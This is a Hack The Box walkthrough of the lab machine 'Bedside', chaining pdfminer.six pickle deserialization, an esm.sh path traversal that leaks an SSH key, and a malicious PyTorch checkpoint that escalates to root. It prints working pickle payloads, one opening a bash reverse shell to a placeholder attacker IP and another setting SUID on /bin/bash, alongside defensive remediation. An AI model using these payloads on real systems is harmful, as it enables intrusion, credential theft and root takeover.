---
title: "Bedside — Hack The Box Walkthrough"
description: "Complete walkthrough of HTB Bedside: vhost discovery (research.bedside.htb), exploiting pdfminer.six deserialization (CVE-2025-64512) via uploaded PDF + pickle.gz for a container shell, pivoting out via esm.sh path traversal (CVE-2025-59341), and escalating to root via PyTorch torch.load() deserialization (CVE-2025-58756)."
pubDate: 2026-07-25
platform: "Hack The Box"
os: "Linux"
difficulty: "Medium"
category: "Web & Container Escape"
order: 6
tags: ["htb", "linux", "vhost", "deserialization", "pdfminer", "pytorch", "lfi"]
---

## 1. Introduction

**Bedside** is a multi-stage Linux machine chaining **three modern deserialization and path-traversal vulnerabilities**: an upload parser bug inside a Docker container, a localhost web-bundler traversal leaking an SSH key, and a shared-volume PyTorch model checkpoint loaded by a `sudo`-permitted script as `root`.

Each stage illustrates a broken **trust boundary**:
1. The upload portal trusts a PDF's embedded font encoding reference to resolve a local gzipped pickle file.
2. The internal `esm.sh` bundler trusts normalized request paths without locking reads to its package root.
3. The host training script trusts a model checkpoint written to a bind-mounted directory shared with the container.

---

## 2. Complete Attack Chain

```text
External Attacker
          |
          v
  VHost Fuzzing (ffuf) -> research.bedside.htb
   File Upload (PDF + .pickle.gz)
          |
          v
  pdfminer.six CMap Deserialization (CVE-2025-64512)
   Reverse Shell -> datawrangler (Docker Container)
          |
          v
  Internal Service (:3000 — esm.sh)
   Path Traversal / LFI (CVE-2025-59341)
          |
          v
  Leaked Host SSH Private Key (developer)
   SSH Login -> Host Access + user.txt
          |
          v
  Shared Writable Model Dir + sudo train script
   PyTorch torch.load() Deserialization (CVE-2025-58756) -> root
```

---

## 3. Reconnaissance & VHost Discovery

Run a full TCP scan:

```bash
sudo nmap -sC -sV -p- --min-rate 1500 <TARGET_IP> -oA nmap/bedside
```

Results show ports **`22` (SSH)** and **`80` (Apache)** open, with **`3000`** filtered externally.

### Why Virtual Host Fuzzing Matters

Name-based virtual hosting routes multiple web applications behind a single IP address and port (`80`/`443`) based solely on the HTTP **`Host`** header. DNS subdomain enumeration does not discover private or unindexed virtual hosts on lab targets; fuzzing the `Host` header directly against Apache reveals them.

Add `bedside.htb` to `/etc/hosts` and fuzz virtual hosts with `ffuf`:

```bash
echo "<TARGET_IP> bedside.htb" | sudo tee -a /etc/hosts

ffuf -u http://bedside.htb/ -H "Host: FUZZ.bedside.htb" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -fs <BASELINE_SIZE> -t 40
```

| Flag | Purpose |
|---|---|
| `-H "Host: FUZZ.bedside.htb"` | Inject wordlist entries into the HTTP `Host` header |
| `-fs <BASELINE_SIZE>` | Filter out the default virtual host's response byte size |
| `-t 40` | Run 40 concurrent HTTP workers |

This reveals **`research.bedside.htb`**. Add it to `/etc/hosts` and inspect the site—it presents a medical-imaging upload portal noting that the following formats are accepted:

```text
jpeg, jpg, png, bmp, tiff, dcm, pdf, archives
```

---

## 4. Initial Foothold: `pdfminer.six` Deserialization (`CVE-2025-64512`)

### Internal Mechanism

Python's `pickle` module is a stack-based virtual machine, **not** a passive data serialization format. During `pickle.load()`, opcodes such as `REDUCE` (`R`) invoke arbitrary callables returned by an object's `__reduce__()` method.

In vulnerable versions of **`pdfminer.six`** (prior to `20251107`; companion bypass `CVE-2025-70559` fixed in `20251230`), `CMapDB._load_data()` resolves custom font **`/Encoding` (CMap)** names extracted from a PDF directly against the filesystem, appends `.pickle.gz`, reads the decompressed bytes, and passes them to **`pickle.loads()`**. When an attacker can both (a) upload a `.pickle.gz` file to a known path and (b) upload a PDF referencing that path inside a font `/Encoding` dictionary, PDF parsing executes arbitrary code immediately.

Testing invalid uploads reveals an error message disclosing the **server's absolute upload path**. This provides the exact target path needed by the CMap reference.

### Generating and Delivering the Payload

Create the malicious `.pickle.gz` payload:

```python
import gzip, pickle, os

class Exploit:
    def __reduce__(self):
        cmd = "bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1'"
        return (os.system, (cmd,))

with gzip.open("evil.pickle.gz", "wb") as f:
    pickle.dump(Exploit(), f)
```

Start a listener (`nc -lvnp 4444`), upload `evil.pickle.gz` first (so it sits at the disclosed upload directory), then upload a crafted PDF whose font `/Encoding` CMap entry points to the uploaded `.pickle.gz` path (without the `.pickle.gz` suffix, depending on how `pdfminer.six` appends it).

Catch the shell as **`datawrangler`** inside a Docker container and upgrade to a full PTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

---

## 5. Pivoting Out of the Container (`CVE-2025-59341`)

Enumerate internal network interfaces, routing, and listening sockets inside the container:

```bash
ss -lntp
ip addr
cat /proc/mounts
```

Notice two key facts:
- Port **`3000`** is running an internal service (an **`esm.sh`** instance) reachable from the container network.
- A datastore volume is bind-mounted into the container (important for the final privilege escalation stage).

The internal `esm.sh` instance is vulnerable to **path traversal / LFI (`CVE-2025-59341`)** where crafted relative path segments escape the expected package directory and read arbitrary files accessible to the server process. Leverage the traversal against port `3000` to read sensitive host files—specifically the developer **SSH private key** (`/home/developer/.ssh/id_rsa`).

Save the key locally, restrict permissions (OpenSSH refuses keys readable by group/others), and authenticate as **`developer`**:

```bash
chmod 600 developer_id_rsa
ssh -i developer_id_rsa developer@bedside.htb
cat ~/user.txt
```

---

## 6. Privilege Escalation to `root`: PyTorch Checkpoint Deserialization (`CVE-2025-58756`)

Check `sudo` permissions as `developer`:

```bash
sudo -l
```

`developer` is permitted to run a **MONAI / PyTorch model training Python script** as `root`. Reading the script reveals that it automatically picks up and loads the newest `.pt` checkpoint from a **shared writable datastore directory**. **`CVE-2025-58756`** specifically affects **MONAI (`<= 1.5.0`)** insecure checkpoint loading (such as `CheckpointLoader`) passing untrusted PyTorch `.pt`/`.pth` files into `torch.load()` without enforcing `weights_only=True`.

### Why `torch.load()` Equals Arbitrary Code Execution

PyTorch `.pt` / `.pth` checkpoint files are standard ZIP archives containing metadata, tensor storage blobs, and a **Python pickle stream** (`data.pkl`). By default in legacy PyTorch configurations (`weights_only=False`), `torch.load()` unpickles `data.pkl` directly—executing any `__reduce__` callable inside the security context of the loading process (`root`). Even when a script performs no `eval()` or `os.system()` itself, calling `torch.load()` on an untrusted path hands over full code execution.

Craft a malicious checkpoint with a newer timestamp inside the writable shared directory (either directly as `developer` or via the container user with write permissions):

```python
import torch, os

class RootPayload:
    def __reduce__(self):
        return (os.system, ("chmod +s /bin/bash",))

torch.save(RootPayload(), "<SHARED_DATASTORE>/model_latest.pt")
```

Run the permitted `sudo` training script as `developer`. When `torch.load()` deserializes `model_latest.pt`, it executes `chmod +s /bin/bash` as `root`. Spawn your root shell:

```bash
/bin/bash -p
id && cat /root/root.txt
```

- `-p`: preserve the effective UID (`euid=0`) when invoking a SUID-root `/bin/bash` binary (without `-p`, Bash drops privileges back to the real UID).

---

## 7. Detection & Defensive Remediation

| Vulnerability | Defensive Control |
|---|---|
| `pdfminer.six` CMap `.pickle.gz` RCE (`CVE-2025-64512`) | Upgrade `pdfminer.six` to a patched release; isolate document parsers in sandboxed, read-only containers with no egress; strip untrusted extensions during upload |
| Path disclosure in upload errors | Return generic validation errors to callers; log full filesystem paths strictly server-side |
| `esm.sh` path traversal (`CVE-2025-59341`) | Patch `esm.sh`, canonicalize and validate resolved paths against an explicit root prefix, and isolate internal services with least-privilege users |
| PyTorch `torch.load()` RCE (`CVE-2025-58756`) | Pass `weights_only=True` on every `torch.load()` call or migrate model weights to **`safetensors`**; never let a host `root` process load artifacts from a container-writable bind mount |

---

## 8. References

- **Python Documentation** — `pickle` module security warning (*The pickle module is not secure*)
- **PyTorch Documentation** — `torch.load()` and `weights_only=True` serialization security
- **Hugging Face `safetensors`** — Safe tensor serialization format design
- **MITRE ATT&CK T1190** — *Exploit Public-Facing Application*
- **MITRE ATT&CK T1611** — *Escape to Host*
- **MITRE ATT&CK T1548.001** — *Abuse Elevation Control Mechanism: Setuid and Setgid*
